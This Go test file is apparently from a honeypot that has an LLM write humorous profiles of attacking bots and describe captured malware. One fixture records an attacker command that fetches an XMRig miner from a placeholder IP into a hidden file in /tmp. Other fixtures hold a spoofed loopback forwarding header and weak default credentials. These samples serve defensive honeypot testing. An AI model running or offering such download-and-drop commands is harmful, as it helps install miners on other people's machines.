package roast

import (
	"context"
	"io"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
	"github.com/tstromberg/confuSSHion/pkg/llm"
	"github.com/tstromberg/confuSSHion/pkg/master/store"
)

type fakeLLMTransport struct {
	body string
}

func (f fakeLLMTransport) RoundTrip(_ *http.Request) (*http.Response, error) {
	return &http.Response{
		StatusCode: http.StatusOK,
		Header:     http.Header{"Content-Type": []string{"application/json"}},
		Body:       io.NopCloser(strings.NewReader(f.body)),
	}, nil
}

func TestWorkerRoastsPendingPersonality(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC()
	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "roast-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		Password:  "123456",
		RemoteIP:  "203.0.113.5",
		StartTime: now,
		EndTime:   now.Add(3 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "apt-get update", Output: "-bash: apt-get: command not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	hash := sess.PersonalityHash

	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The apt-get Amnesiac\",\"latin_name\":\"Botulus aptgetus\",\"archetype\":\"Confused Linux Bot\",\"roast\":\"Demanded apt-get from a 2014 SPARC Solaris server.\",\"dignity_score\":\"1/10 — defeated by SunOS 5.11\",\"signature_move\":\"Ignoring stderr\"}"}}]}`
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: fakeLLMTransport{body: replyJSON}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected 1 roasted personality, got %d", got)
	}

	p, err := st.GetPersonality(ctx, hash)
	if err != nil {
		t.Fatalf("get personality: %v", err)
	}
	if p.Name != "The apt-get Amnesiac" || p.LatinName != "Botulus aptgetus" || p.LLMStatus != "done" {
		t.Fatalf("unexpected roasted personality: %+v", p)
	}
}

type flakyLLMTransport struct {
	calls int
	failN int
	body  string
}

func (f *flakyLLMTransport) RoundTrip(_ *http.Request) (*http.Response, error) {
	f.calls++
	if f.calls <= f.failN {
		return &http.Response{
			StatusCode: http.StatusServiceUnavailable,
			Status:     "503 Service Unavailable",
			Header:     http.Header{"Content-Type": []string{"text/plain"}},
			Body:       io.NopCloser(strings.NewReader("overloaded")),
		}, nil
	}
	return &http.Response{
		StatusCode: http.StatusOK,
		Header:     http.Header{"Content-Type": []string{"application/json"}},
		Body:       io.NopCloser(strings.NewReader(f.body)),
	}, nil
}

func TestWorkerRetriesWithBackoffAndRecovers(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC()
	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "retry-1",
		Env:       "haiku",
		Hostname:  "shredder",
		OS:        "Haiku R1/beta5",
		Arch:      "x86_64",
		User:      "user",
		RemoteIP:  "198.51.100.5",
		StartTime: now,
		EndTime:   now.Add(2 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "systemctl restart sshd", Output: "bash: systemctl: command not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}

	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The Systemd Ghost\",\"latin_name\":\"Daemonus confusedus\",\"archetype\":\"Lost Linux Bot\",\"roast\":\"Demanded systemd on Haiku OS.\",\"dignity_score\":\"1/10 — Haiku said no\",\"signature_move\":\"Calling systemctl everywhere\"}"}}]}`
	tr := &flakyLLMTransport{failN: 1, body: replyJSON}
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: tr},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	worker.baseBackoff = 10 * time.Millisecond
	worker.maxAttempts = 3

	// Attempt 1 fails -> stays pending with llm_attempts=1 and future next_retry.
	if got := worker.ProcessPending(ctx, 5); got != 0 {
		t.Fatalf("expected 0 succeeded on flaky attempt 1, got %d", got)
	}
	p, err := st.GetPersonality(ctx, sess.PersonalityHash)
	if err != nil {
		t.Fatalf("get personality after fail: %v", err)
	}
	if p.LLMStatus != "pending" || p.LLMAttempts != 1 {
		t.Fatalf("expected pending with 1 attempt, got status=%s attempts=%d", p.LLMStatus, p.LLMAttempts)
	}

	// Because llm_next_retry is unix-second granular, push it into the past or wait briefly.
	if err := st.RecordRoastFailure(ctx, sess.PersonalityHash, time.Now().UTC().Add(-time.Second), 3); err != nil {
		t.Fatalf("backdate retry: %v", err)
	}
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected recovery on attempt 2, got %d", got)
	}
	p, err = st.GetPersonality(ctx, sess.PersonalityHash)
	if err != nil {
		t.Fatalf("get personality after recovery: %v", err)
	}
	if p.LLMStatus != "done" || p.LLMAttempts != 0 || p.Name != "The Systemd Ghost" {
		t.Fatalf("unexpected recovered personality: %+v", p)
	}
}

func TestWorkerDescribesPendingSample(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	const sha = "3333333333333333333333333333333333333333333333333333333333333333"
	now := time.Now().UTC()
	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "sample-desc-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		RemoteIP:  "203.0.113.8",
		StartTime: now,
		EndTime:   now.Add(4 * time.Second),
		Samples: []ingest.Sample{
			{
				TS:       now.Add(time.Second),
				SHA256:   sha,
				Size:     131072,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/tmp/.miner",
				Command:  "wget http://198.51.100.2/m -O /tmp/.miner",
				Verdict:  `{"status":"analyzed","severity":"hostile","reason":"XMRig miner","findings":[{"id":"mining/xmrig","desc":"XMRig miner strings","crit":5}]}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	// Mark personality already roasted so ProcessPending only runs the sample describer.
	if err := st.SaveRoast(ctx, &store.Personality{Hash: sess.PersonalityHash, Name: "Already Roasted"}); err != nil {
		t.Fatalf("mark personality done: %v", err)
	}

	replyJSON := `{"choices":[{"message":{"content":"{\"description\":\"An x86_64 ELF XMRig Monero cryptominer dropped to /tmp/.miner on a SPARC Solaris honeypot where it cannot even execute.\"}"}}]}`
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: fakeLLMTransport{body: replyJSON}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected 1 described sample, got %d", got)
	}

	sv, err := st.GetSample(ctx, sha)
	if err != nil {
		t.Fatalf("get sample: %v", err)
	}
	if sv.LLMStatus != "done" || !strings.Contains(sv.LLMDesc, "XMRig") {
		t.Fatalf("unexpected described sample: %+v", sv)
	}
}

func TestWorkerSettleDelayHoldsFreshBurst(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC()
	if _, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "burst-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		Password:  "123456",
		RemoteIP:  "203.0.113.5",
		StartTime: now,
		EndTime:   now.Add(time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "exec", Input: "uname -m", Output: "sun4v\n"},
		},
	}); err != nil {
		t.Fatalf("ingest: %v", err)
	}

	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The Quick Scout\",\"latin_name\":\"Botulus fastus\",\"archetype\":\"Scout\",\"roast\":\"Ran one command.\",\"dignity_score\":\"2/10\",\"signature_move\":\"uname\"}"}}]}`
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: fakeLLMTransport{body: replyJSON}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	worker.SetSettleDelay(2 * time.Minute)
	if got := worker.ProcessPending(ctx, 5); got != 0 {
		t.Fatalf("expected 0 roasts while settling, got %d", got)
	}
	worker.SetSettleDelay(0)
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected 1 roast once settle delay cleared, got %d", got)
	}
}

func TestBuildPromptIsInputOnlyAndOmitsVictimContext(t *testing.T) {
	now := time.Date(2026, 12, 5, 12, 0, 0, 0, time.UTC)
	p := &store.Personality{
		Hash:          "abc123def456",
		Sightings:     4,
		UniqueIPs:     2,
		Targets:       []string{"Haiku R1/beta5", "Oracle Solaris 11.2"},
		CanonicalText: "apt-get update",
	}
	sess := &store.Session{
		ID:            "s1",
		Hostname:      "shredder",
		OS:            "Haiku R1/beta5",
		Arch:          "x86_64",
		User:          "metabase",
		Password:      "hunter2secret",
		AuthMethod:    "https/metabase-validate",
		ClientVersion: "Go-http-client/1.1",
		LocalAddr:     "10.0.0.1:443",
		LoginCommand:  "POST /api/setup/validate",
		LoginCount:    2,
		CommandCount:  3,
		ErrorCount:    3,
		Badges:        []string{"WRONG-ARCH"},
		SSHRequests: []ingest.SSHRequest{
			{TS: now, Type: "http-header", Value: "Host: shredder.internal"},
			{TS: now, Type: "http-header", Value: "X-Forwarded-For: 127.0.0.1"},
			{TS: now, Type: "env", Value: "LANG=C"},
		},
		Samples: []ingest.Sample{
			{Op: "write", Path: "/tmp/x86.elf", Size: 65536, FileType: "ELF 64-bit x86_64"},
		},
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", LoginSID: "l1", Input: "apt-get update", Output: "Haiku: apt-get: command not found\n", ExitCode: 127},
			{TS: now.Add(time.Second), Kind: "cmd", LoginSID: "l1", Input: "apt-get update", Output: "Haiku: apt-get: command not found\n", ExitCode: 127},
			{TS: now.Add(2 * time.Second), Kind: "cmd", LoginSID: "l2", Input: "apt-get update", Output: "Haiku: apt-get: command not found\n", ExitCode: 127},
		},
	}

	// Species prompt must contain ONLY bot inputs and never leak past victim OS/host/responses.
	got := buildPrompt(p, sess)
	for _, want := range []string{
		"Entry: https/metabase-validate (https)",
		"Client: Go-http-client/1.1",
		"Logins: 2",
		"Headers: X-Forwarded-For: 127.0.0.1",
		"SSH reqs: env=LANG=C",
		"Files: write /tmp/x86.elf (65536B, ELF 64-bit x86_64)",
		"$ apt-get update  (x3)",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("buildPrompt() missing %q:\n%s", want, got)
		}
	}
	for _, forbidden := range []string{
		"Haiku", "Solaris", "shredder", "10.0.0.1:443", "hunter2secret",
		"Host:", "command not found", "[exit 127]", "WRONG-ARCH", "reconnect #",
	} {
		if strings.Contains(got, forbidden) {
			t.Errorf("buildPrompt() leaked victim/interaction token %q:\n%s", forbidden, got)
		}
	}

	// Per-OS encounter prompt must retain the specific victim OS, hostname, Host header, and replies.
	envGot := buildEnvPrompt("The Package Optimist", sess)
	for _, want := range []string{
		"Species: The Package Optimist",
		"Entry: https/metabase-validate (https) -> shredder (Haiku R1/beta5/x86_64) @ 10.0.0.1:443",
		"Headers: Host: shredder.internal; X-Forwarded-For: 127.0.0.1",
		"Haiku: apt-get: command not found",
		"[exit 127]",
	} {
		if !strings.Contains(envGot, want) {
			t.Errorf("buildEnvPrompt() missing %q:\n%s", want, envGot)
		}
	}
}

type queuedLLMTransport struct {
	replies []string
	idx     int
}

func (q *queuedLLMTransport) RoundTrip(_ *http.Request) (*http.Response, error) {
	body := q.replies[min(q.idx, len(q.replies)-1)]
	q.idx++
	return &http.Response{
		StatusCode: http.StatusOK,
		Header:     http.Header{"Content-Type": []string{"application/json"}},
		Body:       io.NopCloser(strings.NewReader(body)),
	}, nil
}

func TestWorkerMintsPerOSEncounterRoasts(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Date(2026, 12, 5, 16, 0, 0, 0, time.UTC)
	vaxID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "s1", SID: "vax-1", Env: "netbsd-vax", Hostname: "vaxstation-01",
		OS: "NetBSD 10.1/vax", Arch: "vax", User: "ubuntu", Password: "ubuntu",
		RemoteIP: "165.140.158.172", StartTime: now, EndTime: now.Add(2 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "lspci | grep VGA", Output: "sh: lspci: not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest vax: %v", err)
	}
	winID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "s2", SID: "win-1", Env: "windows11", Hostname: "WORKSTATION-01",
		OS: "Microsoft Windows 11 Pro", Arch: "amd64", User: "deploy", Password: "deploy",
		RemoteIP: "165.140.158.172", StartTime: now.Add(time.Minute), EndTime: now.Add(time.Minute + 2*time.Second),
		Events: []ingest.Event{
			{TS: now.Add(time.Minute), Kind: "cmd", Input: "lspci | grep VGA", Output: "'lspci' is not recognized\n", ExitCode: 1},
		},
	})
	if err != nil {
		t.Fatalf("ingest win: %v", err)
	}

	tr := &queuedLLMTransport{
		replies: []string{
			`{"choices":[{"message":{"content":"{\"name\":\"The Unfortunate Tourist\",\"latin_name\":\"Botulus optimistus\",\"archetype\":\"Blind GPU Scout\",\"roast\":\"Sprays lspci at every port without checking the OS.\",\"dignity_score\":\"1/10\",\"signature_move\":\"blind lspci\"}"}}]}`,
			`{"choices":[{"message":{"content":"{\"title\":\"The Unfortunate Tourist meets a 1993 VAXstation\",\"roast\":\"Demanded lspci from NetBSD 10.1/vax.\"}"}}]}`,
			`{"choices":[{"message":{"content":"{\"title\":\"The Unfortunate Tourist meets an open PowerShell\",\"roast\":\"Ran lspci | grep straight into PowerShell on Windows 11.\"}"}}]}`,
		},
	}
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: tr},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	if got := worker.ProcessPending(ctx, 5); got != 3 {
		t.Fatalf("ProcessPending() = %d, want 3 (1 species + 2 per-OS encounters)", got)
	}

	vaxSess, err := st.GetSession(ctx, vaxID)
	if err != nil {
		t.Fatalf("get vax session: %v", err)
	}
	winSess, err := st.GetSession(ctx, winID)
	if err != nil {
		t.Fatalf("get win session: %v", err)
	}
	if vaxSess.SessionTitle != "The Unfortunate Tourist meets a 1993 VAXstation" || !strings.Contains(vaxSess.PersonalityRoast, "NetBSD") {
		t.Errorf("vax session = title:%q roast:%q", vaxSess.SessionTitle, vaxSess.PersonalityRoast)
	}
	if winSess.SessionTitle != "The Unfortunate Tourist meets an open PowerShell" || !strings.Contains(winSess.PersonalityRoast, "PowerShell") {
		t.Errorf("win session = title:%q roast:%q", winSess.SessionTitle, winSess.PersonalityRoast)
	}
	if strings.Contains(winSess.PersonalityRoast, "NetBSD") {
		t.Errorf("win session roast leaked NetBSD: %q", winSess.PersonalityRoast)
	}
}
